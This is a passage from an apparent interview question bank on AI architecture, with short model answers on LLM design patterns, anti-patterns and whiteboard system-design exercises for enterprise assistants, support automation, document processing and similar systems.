> **Answer:** **Human approval queue:** risky actions proposed by the AI go into a queue; a person reviews each (with context and a preview) and approves, edits, or rejects. Approved actions are executed; all decisions are logged. The workflow waits without blocking resources.

**Q852.** What is the confidence gating pattern?

<!-- answer -->
> **Answer:** **Confidence gating:** the system computes a confidence score for each AI output. High confidence → automatic action; medium → light review; low → human handles it or the system asks for more information. Thresholds are tuned on test data.

**Q853.** Explain the structured output validation-and-repair pattern.

<!-- answer -->
> **Answer:** Validate the model's structured output against a schema. If it fails, send the specific error back to the model to **repair** it (limited retries). If it still fails, use a fallback (default values, another model, or human review). Never pass invalid data downstream.

**Q854.** Describe the context compression pattern.

<!-- answer -->
> **Answer:** **Context compression:** shrink what goes into the model's context — summarize old history, keep only relevant chunks, trim tool outputs, and remove duplicates — to stay within limits and reduce cost while keeping the important information.

**Q855.** What is the memory summarization pattern and where does it lose information?

<!-- answer -->
> **Answer:** **Memory summarization:** replace old conversation or memory with shorter summaries.
>
> It loses: exact numbers, names, quotes, small details, and nuance; sometimes it adds wrong details. Protect key facts by storing them separately in structured form.

### 10.2 Pattern Application (Q856–Q900)

**Q856.** Given a document classification workload, which pattern do you choose and why?

<!-- answer -->
> **Answer:** **Routing + structured output (+ cascade).**
>
> - Use a small, fast model with a fixed list of categories (enum) and structured output.
> - Add a confidence check: low confidence → escalate to a stronger model or human (cascade).
> - Use batch APIs for large volumes.
>
> Why: classification is simple, high-volume, and needs consistent, checkable outputs.

**Q857.** Given a complex research task, which patterns compose and in what order?

<!-- answer -->
> **Answer:** Order:
>
> 1. **Plan-and-execute / orchestrator:** break the research question into sub-questions.
> 2. **Parallelization:** workers research sub-questions at the same time (with tool use: search, read).
> 3. **Extract-then-reason:** pull facts into a structured form.
> 4. **Synthesis** by the orchestrator.
> 5. **Evaluator-optimizer:** check the report for gaps and citations, then refine.

**Q858.** When would you choose cascade over routing?

<!-- answer -->
> **Answer:**
>
> - **Routing:** when you can tell up front which path is best (clear request types).
> - **Cascade:** when you can't tell how hard a request is until you try — start cheap and escalate only if the answer is weak. Choose cascade when difficulty is hard to predict but easy to check afterward.

**Q859.** When does reflection actively hurt output quality?

<!-- answer -->
> **Answer:** Reflection hurts when:
>
> - The critic has no real evidence and "fixes" correct answers.
> - It makes answers longer and less clear.
> - The task is simple (no room for improvement, only cost).
> - Feedback is vague, causing random changes.
>
> Use objective checks and keep the original if the revision isn't better.

**Q860.** Design a pattern for a workflow where three extraction steps must all succeed.

<!-- answer -->
> **Answer:**
>
> - Run the three steps (in parallel if independent).
> - Validate each output.
> - Retry failed steps (with repair).
> - Only continue when all three pass (a join/barrier step).
> - If one still fails, mark the whole item for human review instead of using partial data.

**Q861.** Which pattern handles "the model sometimes returns invalid JSON," and what's the fallback?

<!-- answer -->
> **Answer:** **Structured output + validation-and-repair.**
>
> - Use strict structured outputs/schemas.
> - Validate; on failure, send errors back for repair (1–2 tries).
> - Fallback: try a stronger model, or send to a human/error queue.

**Q862.** Design a pattern for handling a request that may need 1 or 30 tool calls.

<!-- answer -->
> **Answer:** **Agent loop with budgets** (tool-use pattern).
>
> - Let the model decide how many calls it needs.
> - Set a maximum (for example 30) and a cost/time budget.
> - Run independent calls in parallel.
> - Return partial results if limits are reached.

**Q863.** Which pattern would you use to reduce hallucination in summarization?

<!-- answer -->
> **Answer:**
>
> - **Extract-then-reason:** extract key facts first, then summarize from those facts.
> - Require citations to the source.
> - **Evaluator** step that checks each claim against the source.
> - Use low creativity and clear instructions.

**Q864.** Design a pattern for a workflow with a strict latency budget and variable task complexity.

<!-- answer -->
> **Answer:** **Routing (or cascade) with time budgets.**
>
> - Simple requests → fast model.
> - Complex ones → stronger model, but with a time limit.
> - Stream output.
> - If time runs out, return the best available answer.

**Q865.** When is a deterministic state machine better than an agent, and how do you tell?

<!-- answer -->
> **Answer:** A state machine is better when the steps and rules are known, the process must be auditable and predictable, and errors are costly.
>
> Tell by asking: "Can I draw every step and decision as a flowchart?" If yes, use a state machine (and LLM calls inside steps if needed). If the path changes based on unpredictable information, consider an agent.

**Q866.** Design a pattern for combining a rules engine with an LLM.

<!-- answer -->
> **Answer:**
>
> - The **LLM** understands messy input (emails, documents) and turns it into structured data.
> - The **rules engine** makes the actual decision using clear rules.
> - The LLM can then explain the decision in plain language.
>
> This keeps decisions consistent and auditable.

**Q867.** Which pattern handles a task requiring both breadth and depth of search?

<!-- answer -->
> **Answer:**
>
> - **Breadth:** parallel search across many sources or sub-topics (fan-out).
> - **Depth:** for promising leads, iterative deeper searching (agentic loop).
> - An orchestrator balances both with budgets.

**Q868.** Design a pattern for multi-document comparison and synthesis.

<!-- answer -->
> **Answer:**
>
> - **Extract-then-reason:** pull the same fields from each document into a table (map step, in parallel).
> - **Compare** the table (reduce step).
> - Write the synthesis with citations to each document.

**Q869.** Which pattern do you use when the answer must be verified against a source of truth?

<!-- answer -->
> **Answer:** **Verification pattern:** after the model answers, check it against the source of truth — a database query, API, or calculation — in code. If it doesn't match, correct it or reject the answer.

**Q870.** Design a pattern for progressive disclosure of information to the model.

<!-- answer -->
> **Answer:** Start with a small amount of information (summaries, a list of available documents/tools). Let the model **ask for more** when needed (open a document, load a tool, fetch details). This keeps context small and focused.

**Q871.** When would you use voting/ensemble and how do you resolve ties?

<!-- answer -->
> **Answer:** Use voting when one wrong answer is costly and answers can be compared (classification, yes/no, numbers).
>
> Ties: use an odd number of voters; use a stronger "tie-breaker" model; or send ties to a human.

**Q872.** Design a pattern for a workflow where the user can interrupt and redirect mid-execution.

<!-- answer -->
> **Answer:**
>
> - Run the workflow in steps with saved state.
> - Check for new user messages between steps.
> - When interrupted: pause, save state, read the new instruction, replan from the current point.
> - Cancel any pending risky actions.

**Q873.** Which pattern supports resuming a failed workflow at the failure point?

<!-- answer -->
> **Answer:** **Checkpointing / durable workflow** (write-ahead log). Save the result of each step. On failure, restart from the last successful step instead of the beginning.

**Q874.** Design a pattern for handling a task that exceeds the context window by 10x.

<!-- answer -->
> **Answer:** **Map-reduce** (or hierarchical summarization), or **RAG** if only parts are relevant.
>
> - Split into chunks that fit.
> - Process each chunk; combine results.
> - For questions, retrieve only the relevant parts.

**Q875.** Which pattern reduces cost the most for a workload with 70% repeated queries?

<!-- answer -->
> **Answer:** **Caching:** an exact-match cache plus a semantic cache for similar questions, and prompt caching for the rest. With 70% repeated queries, caching can cut costs by a large share.

**Q876.** Design a pattern for gradually increasing autonomy as confidence grows.

<!-- answer -->
> **Answer:** **Graduated autonomy** with confidence gating:
>
> - Start with human approval for everything.
> - Track accuracy per action type.
> - When accuracy is proven high, allow automatic actions for that type (with sampling and monitoring).
> - Roll back autonomy if errors rise.

**Q877.** Which patterns would you standardize as a platform team, and which would you leave to app teams?

<!-- answer -->
> **Answer:** **Standardize (platform):** guardrails, gateway access, fallback chains, circuit breakers, caching, structured output validation, approval queues, idempotency, logging/tracing, evaluation.
>
> **Leave to app teams:** task-specific prompts, routing logic, agent designs, and business workflows.

**Q878.** Design an anti-pattern catalogue: name six AI architecture anti-patterns you've seen.

<!-- answer -->
> **Answer:** Six anti-patterns:
>
> 1. One giant prompt that does everything.
> 2. Agents for simple fixed tasks.
> 3. No evaluation (testing by "it looks good").
> 4. Unlimited context growth.
> 5. Agents with admin credentials.
> 6. Fine-tuning to add facts.
>
> (Others: no fallbacks for provider outages; trusting model output without validation.)

**Q879.** Why is "one giant prompt that does everything" an anti-pattern, and when is it actually fine?

<!-- answer -->
> **Answer:** It's an anti-pattern because it's hard to test, change, and debug; instructions conflict; and it costs many tokens on every call.
>
> It's fine for small, simple apps with one task, early prototypes, or when the prompt is still short and clear.

**Q880.** Why is "agent for everything" an anti-pattern?

<!-- answer -->
> **Answer:** Agents are slower, costlier, less predictable, and harder to test than simple workflows. Many tasks have fixed steps that don't need an agent's flexibility. Use agents only where the path truly can't be planned in advance.

**Q881.** Explain the anti-pattern of evaluating with the same model that generated the output — and when it's acceptable.

<!-- answer -->
> **Answer:** Using the same model to judge its own output can be biased: it may like its own style and share the same blind spots.
>
> Acceptable when: the judge has a different prompt and clear rubric, it's checking objective things (format, citations present), it's been validated against human labels, or for quick early testing.

**Q882.** Why is "fine-tune first" usually an anti-pattern?

<!-- answer -->
> **Answer:** Fine-tuning first skips cheaper, faster options. It's costly, slow to update, can't add fresh facts well, needs good data, and ties you to one model version. Usually prompting and RAG solve the problem; fine-tune only when tests show they can't.

**Q883.** Explain the anti-pattern of unbounded context accumulation.

<!-- answer -->
> **Answer:** Unbounded context accumulation: keep adding every message and tool result to the context forever. Cost and latency grow every turn, quality drops (lost in the middle), and eventually requests fail at the limit. Use summarization, trimming, and memory stores.

**Q884.** Why is "wrap the model in a thin abstraction" often an anti-pattern?

<!-- answer -->
> **Answer:** A thin abstraction often hides important provider features (caching, thinking, citations), treats all models as the same (they aren't), and gives a false sense that switching is free. Better: an abstraction with escape hatches for provider features, plus per-model testing.

**Q885.** Design a decision tree that takes a use case to a pattern in five questions.

<!-- answer -->
> **Answer:**
>
> 1. Can the steps be written in advance? → yes: **workflow/chain**; no: continue.
> 2. Does it need private or fresh knowledge? → add **RAG**.
> 3. Does it need actions or live data? → add **tools**.
> 4. Is it high-risk? → add **guardrails, approvals, verification**.
> 5. Are requests very different in difficulty? → add **routing or cascade**.
>
> Unpredictable paths → **agent** with budgets.

**Q886.** Given a support-deflection use case, compose the full pattern stack.

<!-- answer -->
> **Answer:**
>
> - **Guardrail sandwich** (safety in and out).
> - **Routing** by intent (FAQ, account question, action request).
> - **RAG** over help articles for answers.
> - **Tool use** for account data and simple actions.
> - **Confidence gating** → human handoff with summary.
> - **Caching** for common questions.
> - **Fallback chain** for outages.

**Q887.** Given a document-processing use case with compliance review, compose the pattern stack.

<!-- answer -->
> **Answer:**
>
> - **Extract-then-reason** with structured outputs.
> - **Validation-and-repair** for schemas.
> - **Confidence gating.**
> - **Human approval queue** for compliance review.
> - **Saga/idempotency** for writing results to systems.
> - **Audit logging** of every step.

**Q888.** Given a sales-research use case, compose the pattern stack and justify each choice.

<!-- answer -->
> **Answer:**
>
> - **Plan-and-execute:** plan what to research about the account.
> - **Parallelization:** gather from CRM, news, and website in parallel (tool use + RAG).
> - **Extract-then-reason:** pull key facts.
> - **Synthesis** into a brief with citations (so sellers can trust it).
> - **Caching** for companies researched recently (saves cost).

**Q889.** Given a code-migration use case, compose the pattern stack.

<!-- answer -->
> **Answer:**
>
> - **Plan-and-execute:** plan migration by module.
> - **Orchestrator-workers:** workers convert files in parallel.
> - **Evaluator-optimizer with real checks:** compile and run tests; fix until passing.
> - **Human approval** via code review.
> - **Strangler fig:** migrate gradually.

**Q890.** Given a real-time voice assistant, which patterns are ruled out by latency?

<!-- answer -->
> **Answer:** Ruled out (too slow): long agent loops, reflection rounds, tree of thoughts, self-consistency voting, map-reduce, and heavy reasoning. Use: fast routing, small fast models, caching, streaming, and quick single tool calls.

**Q891.** Design the pattern for an AI feature that must work with 3 seconds of user attention.

<!-- answer -->
> **Answer:**
>
> - Show something useful immediately: a fast model or cached answer, streamed.
> - One short answer with the key point first.
> - Offer "more details" on request.
> - Routing to a fast path; heavy work only if the user asks.

**Q892.** Design the pattern stack for a workflow with a legal sign-off requirement.

<!-- answer -->
> **Answer:**
>
> - AI drafts the work (with citations).
> - **Validation** checks.
> - **Human approval queue** for legal sign-off (with the approver's name and time).
> - Only approved outputs are released.
> - Full audit trail.

**Q893.** Which pattern would you use for a task where the model must ask clarifying questions first?

<!-- answer -->
> **Answer:** **Clarification pattern:** detect missing or unclear information (with a classifier or the model itself); ask focused clarifying questions before starting; then run the task with the complete information. Limit the number of questions.

**Q894.** Design a pattern for AI output that must be consistent across repeated identical requests.

<!-- answer -->
> **Answer:**
>
> - Cache answers by request (same input → same stored answer).
> - Low randomness; pinned model and prompt versions.
> - Structured outputs.
> - For key questions, use pre-approved answers.

**Q895.** How do you convert an inconsistent generative task into a deterministic one architecturally?

<!-- answer -->
> **Answer:**
>
> - Turn the task into choosing from fixed options (classification) instead of free text.
> - Use templates with slots filled by extracted values.
> - Do calculations and decisions in code/rules.
> - Use structured outputs and validation.
> - Cache results.

**Q896.** Design a pattern library structure you'd publish internally. What does each entry contain?

<!-- answer -->
> **Answer:** Each pattern entry contains:
>
> - Name and short description.
> - When to use and when not to use.
> - Diagram.
> - Example code or template.
> - Costs, latency, and risks.
> - How to evaluate it.
> - Related patterns.
> - Real examples from teams.

**Q897.** How do you get 30 teams to actually adopt your pattern library?

<!-- answer -->
> **Answer:**
>
> - Make patterns easy to use: ready code, SDKs, templates.
> - Show success stories and numbers.
> - Include them in the golden path and architecture reviews.
> - Train teams; office hours.
> - Ask for feedback and improve.
> - Make the platform's default way the pattern way.

**Q898.** Design a pattern for handling ambiguity in user intent.

<!-- answer -->
> **Answer:**
>
> - Detect ambiguity (multiple possible meanings, missing details).
> - If low risk: pick the most likely meaning and state the assumption.
> - If high risk: ask a clarifying question.
> - Offer options ("Did you mean A or B?").

**Q899.** Design a pattern for graceful failure that preserves user trust.

<!-- answer -->
> **Answer:**
>
> - Be honest: say what went wrong in simple words.
> - Give a useful fallback: partial results, search links, cached info.
> - Offer next steps: retry, contact a human.
> - Never show made-up answers to hide a failure.
> - Log the failure and fix it.

**Q900.** Whiteboard a pattern-selection framework you'd teach to a team of 50 engineers.

<!-- answer -->
> **Answer:** Teach a simple flow:
>
> 1. **Start simple:** single prompt → chain → workflow → agent (move right only when needed).
> 2. **Add knowledge:** RAG for facts.
> 3. **Add actions:** tools with permissions.
> 4. **Add reliability:** validation, fallbacks, circuit breakers, idempotency.
> 5. **Add safety:** guardrail sandwich, approvals, confidence gating.
> 6. **Add efficiency:** routing, cascade, caching.
> 7. **Measure everything** with evals and cost tracking.
>
> Use a one-page cheat sheet with examples for each.

---

[↑ Back to contents](#contents)

<a id="section-11"></a>

## Section 11 — Whiteboard & System Design Exercises (Q901–Q960)

*Treat each as a 45-minute exercise. Clarify requirements first, sketch the architecture, state trade-offs, then name your metrics and failure modes.*

**Q901.** Design an enterprise AI assistant for 100,000 employees across 30 countries.

<!-- answer -->
> **Answer:** **Clarify:** languages, data sources, privacy laws per country, success metric (time saved).
>
> **Design:** SSO login → assistant UI (web, Teams/Slack) → AI gateway → orchestrator → permission-aware RAG over company content + tools for HR/IT systems.
>
> **Regions:** deployments in several regions for data residency (EU data stays in EU).
>
> **Safety:** PII redaction, guardrails, audit logs.
>
> **Trade-off:** regional stacks cost more but meet local laws.
>
> **Measure:** adoption, answer quality (sampled), time saved, cost per user.

**Q902.** Design a customer support automation system handling 500,000 tickets/month.

<!-- answer -->
> **Answer:**
>
> - About 16,000 tickets/day.
> - AI classifies and routes every ticket; answers common ones with RAG over help articles; takes simple actions through tools (with limits).
> - Human handoff with a summary for complex cases.
> - Batch processing for non-urgent work; caching for common questions.
> - **Measure:** deflection rate, CSAT, reopen rate, cost per ticket.

**Q903.** Design an AI-powered document processing system for insurance claims.

<!-- answer -->
> **Answer:**
>
> - Intake: upload photos, PDFs, forms → OCR and multimodal extraction into structured fields.
> - Validation rules and fraud checks.
> - AI summarizes the claim and suggests a decision with evidence.
> - Human adjusters approve by value/risk tier.
> - Audit log of every step.
> - **Measure:** processing time, accuracy of extracted fields, fraud caught.

**Q904.** Design a code review assistant for a 5,000-engineer organization.

<!-- answer -->
> **Answer:**
>
> - Triggered on each pull request.
> - Retrieves context: changed files, related code, team guidelines.
> - Comments only on important issues (bugs, security, performance) with high confidence.
> - Runs in a sandbox; read-only access.
> - **Trade-off:** fewer comments but more useful ones (avoid noise).
> - **Measure:** comment acceptance rate, bugs caught, developer satisfaction.

**Q905.** Design an AI sales research assistant integrated with a CRM.

<!-- answer -->
> **Answer:**
>
> - Tools to read the CRM account, news, company website, and filings.
> - Agent gathers information in parallel, extracts key facts, and writes a short brief with citations.
> - Saves the brief to the CRM after the seller approves.
> - Caches results per company.
> - **Measure:** seller time saved, usage, win rate changes.

**Q906.** Design a contract analysis and risk-flagging platform for a legal department.

<!-- answer -->
> **Answer:**
>
> - Ingest contracts; extract clauses and key terms with structured outputs and citations.
> - Compare clauses with the legal playbook (RAG over approved positions).
> - Flag risky or non-standard clauses with explanations.
> - Lawyers review and decide.
> - **Measure:** review time, missed risks (audits), lawyer satisfaction.

**Q907.** Design a clinical documentation assistant with HIPAA constraints.

<!-- answer -->
> **Answer:**
>
> - HIPAA setup: BAA with all vendors, encryption, access logs.
> - Record the visit (with consent) → speech-to-text → draft note in the EHR format.
> - Clinician reviews and signs every note.
> - Minimum PHI sent; strict retention.
> - **Measure:** documentation time saved, note accuracy, clinician satisfaction.

**Q908.** Design a financial research assistant with citation requirements and market data feeds.

<!-- answer -->
> **Answer:**
>
> - Market data feeds through tools (live prices, filings).
> - RAG over research reports and filings with citations.
> - Numbers come from data tools, not the model's memory; verify numbers against sources.
> - Every claim cited; answers show data timestamps.
> - **Measure:** citation accuracy, analyst time saved.

**Q909.** Design an AI system for regulatory compliance monitoring across 12 jurisdictions.

<!-- answer -->
> **Answer:**
>
> - Monitor regulators' publications in 12 jurisdictions (crawlers, feeds).
> - AI summarizes changes and maps them to internal policies and controls.
> - Experts review and assign actions.
> - Track to completion.
> - **Measure:** time from publication to assessment, coverage, missed changes.

**Q910.** Design a multilingual customer chatbot serving 18 languages.

<!-- answer -->
> **Answer:**
>
> - Multilingual model; answer in the user's language.
> - Multilingual retrieval over the knowledge base.
> - Language-specific evaluation sets and native-speaker review.
> - Fallback to human agents per language.
> - **Measure:** quality and CSAT per language.

**Q911.** Design a voice-based AI agent for a call center with 800 concurrent calls.

<!-- answer -->
> **Answer:**
>
> - Streaming speech-to-text → fast LLM → streaming text-to-speech.
> - Low latency (under ~1 second per turn); barge-in support.
> - Tools for account lookup and simple actions.
> - Hand off to humans with context.
> - Scale to 800 concurrent calls with autoscaling.
> - **Measure:** containment rate, latency, CSAT.

**Q912.** Design an AI system that drafts and sends 50,000 personalized emails per day.

<!-- answer -->
> **Answer:**
>
> - Customer data + templates → AI drafts personalized emails.
> - Automatic checks: brand, compliance, opt-out status, spam rules.
> - Human review on a sample and on new templates.
> - Batch generation overnight; sending through an email platform with rate limits.
> - **Measure:** open/click rates, complaints, unsubscribes.

**Q913.** Design an internal search system that replaces an enterprise search portal.

<!-- answer -->
> **Answer:**
>
> - Connectors to all sources with permissions.
> - Hybrid search with AI answers on top (RAG with citations).
> - Personalized ranking.
> - Gradual migration from the old portal.
> - **Measure:** search success rate, time to find, usage.

**Q914.** Design an AI-powered onboarding assistant for new employees.

<!-- answer -->
> **Answer:**
>
> - 30-day plan per role.
> - RAG over HR, IT, and team documents filtered by the new hire's permissions.
> - Tools for IT requests and HR forms.
> - Reminders and progress tracking.
> - **Measure:** time to productivity, questions answered, satisfaction.

**Q915.** Design an AI system for supply chain exception handling.

<!-- answer -->
> **Answer:**
>
> - Monitor orders, shipments, and supplier updates.
> - AI detects exceptions and proposes options (reroute, alternate supplier).
> - Small fixes automatic; bigger ones need planner approval.
> - **Measure:** time to resolve exceptions, stockouts avoided.

**Q916.** Design an AI assistant embedded in a mobile app with offline requirements.

<!-- answer -->
> **Answer:**
>
> - A small on-device model for basic tasks offline.
> - Cached content and data on the device.
> - Cloud model when online for complex tasks.
> - Queue actions offline and sync later.
> - **Measure:** offline success rate, sync errors.

**Q917.** Design an AI system that generates and validates test cases from requirements.

<!-- answer -->
> **Answer:**
>
> - Read requirements; generate test cases in a structured format.
> - Validate: each requirement covered (traceability), no duplicates.
> - Run generated tests; use mutation testing to check they catch bugs.
> - QA engineers review.
> - **Measure:** coverage, bugs caught, review time.

**Q918.** Design a data-analysis agent that queries a warehouse and produces charts.

<!-- answer -->
> **Answer:**
>
> - Semantic layer describing tables and metrics.
> - Agent writes SQL, validates it, runs it read-only with row limits.
> - Creates charts with a plotting tool in a sandbox.
> - Shows the SQL and data used.
> - **Measure:** correct answers on a test set, analyst time saved.

**Q919.** Design an AI system for real-time fraud investigation support.

<!-- answer -->
> **Answer:**
>
> - Real-time features and fraud scores from ML models.
> - Precomputed customer summaries.
> - AI copilot summarizes the case and suggests next steps; analysts decide.
> - **Measure:** investigation time, accuracy.

**Q920.** Design an AI feature that summarizes 3-hour meeting recordings with action items.

<!-- answer -->
> **Answer:**
>
> - Transcribe with speaker labels.
> - Map-reduce summarization by segments.
> - Extract action items (owner, due date) with structured outputs.
> - Links to timestamps.
> - **Measure:** summary accuracy (user ratings), action item accuracy.

**Q921.** Design an AI system that migrates 2 million lines of legacy code.

<!-- answer -->
> **Answer:**
>
> - Analyze and document the code first.
> - Migrate module by module (strangler fig).
> - AI converts code; tests and parallel runs prove equivalence.
> - Engineers review every change.
> - **Measure:** modules migrated, test pass rate, defects after release.

**Q922.** Design a knowledge management system that stays current without manual curation.

<!-- answer -->
> **Answer:**
>
> - Connectors with change events keep content fresh automatically.
> - Detect stale, duplicate, and conflicting content; alert owners.
> - Learn gaps from unanswered questions; draft new articles for approval.
> - **Measure:** freshness, unanswered question rate.

**Q923.** Design an AI grading system for 200,000 student essays.

<!-- answer -->
> **Answer:**
>
> - Rubric-based scoring with an LLM; structured scores and feedback.
> - Calibrate against teacher grades on samples.
> - Teachers review flagged and borderline essays.
> - Fairness checks across student groups.
> - Batch processing for scale.
> - **Measure:** agreement with teachers, appeals.

**Q924.** Design an AI-powered incident response copilot for an SRE team.

<!-- answer -->
> **Answer:**
>
> - Gathers alerts, logs, metrics, recent deploys automatically.
> - Summarizes the incident and suggests causes and runbook steps.
> - Low-risk actions with approval; drafts the postmortem.
> - **Measure:** time to detect and resolve, engineer trust.

**Q925.** Design a personalization engine that uses an LLM without violating privacy rules.

<!-- answer -->
> **Answer:**
>
> - Use only consented data; minimize data sent to the model.
> - Use IDs and categories instead of raw personal data.
> - Compute personalization features in your own systems; the LLM only writes content.
> - Respect opt-outs and regional laws.
> - **Measure:** engagement, privacy complaints.

**Q926.** Design an AI system that reviews and approves expense reports.

<!-- answer -->
> **Answer:**
>
> - Extract data from receipts (OCR + LLM).
> - Check against policy rules (limits, categories).
> - Auto-approve simple compliant reports; send others to managers.
> - Fraud detection on patterns.
> - **Measure:** processing time, policy violations caught.

**Q927.** Design a marketing content generation platform with brand-safety controls.

<!-- answer -->
> **Answer:**
>
> - Templates and brand guidelines.
> - AI generates content per channel and audience.
> - Automatic brand, legal, and safety checks.
> - Human approval workflow.
> - **Measure:** time to publish, brand violations, performance.

**Q928.** Design an AI system for product catalog enrichment across 10M SKUs.

<!-- answer -->
> **Answer:**
>
> - Batch AI extraction of attributes from text and images.
> - Normalize to the category schema.
> - Validation rules; low-confidence items to human review.
> - Batch APIs for cost.
> - **Measure:** attribute completeness and accuracy, search conversion.

**Q929.** Design an AI agent that manages IT service requests end to end.

<!-- answer -->
> **Answer:**
>
> - Classify requests; collect missing details by asking the user.
> - Tools to perform actions (access grants, software installs) with approvals per policy.
> - Update the ticket and notify the user.
> - **Measure:** automation rate, resolution time, errors.

**Q930.** Design a real-time translation system for a global video conferencing product.

<!-- answer -->
> **Answer:**
>
> - Streaming speech-to-text → translation → captions (or voice).
> - Low latency is key: fast models, streaming everywhere, servers near users.
> - Show captions in each participant's language.
> - **Measure:** latency, translation quality ratings.

**Q931.** Design an AI system that reads emails and updates a CRM automatically.

<!-- answer -->
> **Answer:**
>
> - Read emails (with permission); extract contacts, deal updates, and tasks.
> - Match to CRM records.
> - Propose updates; the user confirms (or auto-apply for low-risk fields).
> - Treat email content as untrusted.
> - **Measure:** CRM data completeness, time saved, wrong updates.

**Q932.** Design an AI assistant for field technicians with poor connectivity.

<!-- answer -->
> **Answer:**
>
> - Mobile app with offline manuals and troubleshooting guides.
> - On-device search and small model.
> - Cloud AI when connected.
> - Sync logs and updates later.
> - **Measure:** first-time fix rate.

**Q933.** Design an AI-driven pricing recommendation system with human approval.

<!-- answer -->
> **Answer:**
>
> - Pricing models (ML) compute recommendations from data.
> - LLM explains the reasons.
> - Rules check limits (margin, legal).
> - A pricing manager approves changes.
> - **Measure:** margin, sales, approval rate.

**Q934.** Design an AI system that monitors 5,000 news sources for risk signals.

<!-- answer -->
> **Answer:**
>
> - Ingest news feeds; deduplicate.
> - Classify relevance and risk type with fast models; extract entities (companies, events).
> - Alert on high-risk signals; daily summaries.
> - **Measure:** precision of alerts, time to alert.

**Q935.** Design a compliance chatbot that must never give incorrect regulatory guidance.

<!-- answer -->
> **Answer:**
>
> - Answer only from approved regulatory sources, with citations.
> - Strict verification of every claim.
> - Refuse or escalate when unsure.
> - Compliance experts review samples and high-risk topics.
> - **Honest note:** "never incorrect" cannot be fully guaranteed — design for very low error with refusals and human review.

**Q936.** Design an AI system that reconciles data discrepancies across three ERPs.

<!-- answer -->
> **Answer:**
>
> - Extract data from three ERPs into one place.
> - Rules and matching logic find discrepancies.
> - AI explains discrepancies and suggests fixes.
> - Humans approve corrections; changes written back with audit logs.
> - **Measure:** discrepancies found and resolved, time saved.

**Q937.** Design a developer platform that lets teams ship AI features in a week.

<!-- answer -->
> **Answer:**
>
> - Golden path: templates, SDK, gateway access, RAG and agent building blocks.
> - Built-in guardrails, logging, and evaluation.
> - Self-service setup; fast reviews for low-risk features.
> - Documentation and examples.
> - **Measure:** time to first production feature.

**Q938.** Design an AI evaluation platform used by 40 product teams.

<!-- answer -->
> **Answer:**
>
> - Shared service for running evaluations (datasets, judges, metrics).
> - Teams bring their own test sets and rubrics.
> - CI integration and dashboards.
> - Judge validation against humans.
> - **Measure:** adoption, regressions caught.

**Q939.** Design an AI observability platform from scratch.

<!-- answer -->
> **Answer:**
>
> - Collect traces (OpenTelemetry) from gateways and apps.
> - Store logs (redacted), metrics, and traces.
> - Cost calculation per request.
> - Quality scores from sampled evaluations.
> - Dashboards and alerts.
> - **Measure:** time to detect and diagnose issues.

**Q940.** Design a prompt management system for an enterprise with 2,000 prompts.

<!-- answer -->
> **Answer:**
>
> - Central prompt registry with versions, owners, and tags.
> - Templates and shared blocks.
> - Testing with eval sets before release.
> - Approvals and environment pins.
> - Search and usage analytics.

**Q941.** Design an AI gateway serving 200 internal applications.

<!-- answer -->
> **Answer:**
>
> - Central gateway (multiple regions, highly available).
> - Auth per app, quotas, routing, caching, logging, cost tracking, PII redaction.
> - Multi-provider support with failover.
> - Self-service onboarding for apps.
> - **Measure:** uptime, added latency, cost savings.

**Q942.** Design a multi-agent system that runs a weekly business review.

<!-- answer -->
> **Answer:**
>
> - Orchestrator runs on a schedule.
> - Data agents pull metrics from each system.
> - Analyst agent explains changes; writer agent drafts the review.
> - Humans review before sharing.
> - Numbers come from queries, not the model.

**Q943.** Design an AI system with a hard requirement of zero data retention anywhere.

<!-- answer -->
> **Answer:**
>
> - Use providers with zero-retention agreements (or self-hosted models).
> - Do not store prompts or outputs in your own logs (metadata only).
> - No caching of content.
> - Short-lived memory only.
> - **Trade-off:** harder debugging and no history.

**Q944.** Design an AI system for a government agency with air-gapped classified data.

<!-- answer -->
> **Answer:**
>
> - Self-hosted open-weight models inside the air-gapped network.
> - Local RAG and storage.
> - Secure process for importing models and updates.
> - Strict access control and auditing.
> - Local monitoring and evaluation.

**Q945.** Design an AI product for 50M consumer users at $0.002 cost per session.

<!-- answer -->
> **Answer:**
>
> - $0.002 per session needs a very small model, heavy caching, short prompts, and very short answers.
> - Route most traffic to the cheapest model; limit usage per user.
> - Consider on-device models for some tasks.
> - **Measure:** cost per session, engagement.

**Q946.** Design an AI system where 100% of outputs must be human-reviewed at 10,000/day.

<!-- answer -->
> **Answer:**
>
> - AI drafts everything into a review queue.
> - Pre-checks highlight risky parts so reviewers work faster.
> - Enough reviewers: 10,000/day × ~1 minute = ~170 hours/day.
> - Good review UI with bulk actions.
> - **Measure:** review throughput, error rate.

**Q947.** Design a system that detects AI-generated content in user submissions.

<!-- answer -->
> **Answer:**
>
> - Use detection models and signals (writing patterns, metadata, watermarks if available).
> - Treat results as **probability**, not proof — detection is not fully reliable.
> - Use human review before any penalty.
> - Allow appeals.

**Q948.** Design an AI-powered recommendation system for an e-commerce site with 100M users.

<!-- answer -->
> **Answer:**
>
> - Classic recommendation models (collaborative filtering, embeddings) for scale.
> - LLM for explanations, search understanding, and product descriptions — not for every recommendation (too costly at 100M users).
> - Precompute recommendations; cache.
> - **Measure:** click-through, conversion.

**Q949.** Design an AI system that must be certified under the EU AI Act as high-risk.

<!-- answer -->
> **Answer:**
>
> - Risk management system and documentation.
> - Data governance (quality, bias checks).
> - Logging and traceability.
> - Human oversight with real power.
> - Accuracy, robustness, and security testing.
> - Transparency to users.
> - Conformity assessment and post-market monitoring.

**Q950.** Design a migration from an existing rules-based chatbot serving 2M users.

<!-- answer -->
> **Answer:**
>
> - Keep the old chatbot running.
> - Add AI for the most common intents first (routing between old and new).
> - A/B test with a small share of users.
> - Expand gradually; fall back to the old bot on failure.
> - **Measure:** resolution, CSAT, escalations.

**Q951.** Design a platform that lets customers bring their own model.

<!-- answer -->
> **Answer:**
>
> - A standard model interface (API contract).
> - Customers register their model endpoint.
> - The platform tests it (eval suite) before enabling.
> - Security review and isolation.
> - Monitoring per customer model.

**Q952.** Design an AI system that operates on streaming data with sub-second decisions.

<!-- answer -->
> **Answer:**
>
> - Stream processing (Kafka, Flink).
> - Fast ML models or rules for sub-second decisions.
> - LLMs only for slower explanation or review steps.
> - Precomputed features.
> - **Measure:** latency, decision accuracy.

**Q953.** Design an AI-powered ETL system that self-heals on schema changes.

<!-- answer -->
> **Answer:**
>
> - Detect schema changes automatically.
> - AI suggests mapping updates.
> - Tests validate the new mapping on sample data.
> - Auto-apply safe changes; humans approve risky ones.
> - Alerts and rollback.

**Q954.** Design an AI system that must produce identical output for identical input, forever.

<!-- answer -->
> **Answer:**
>
> - LLMs can't guarantee identical output forever (models change).
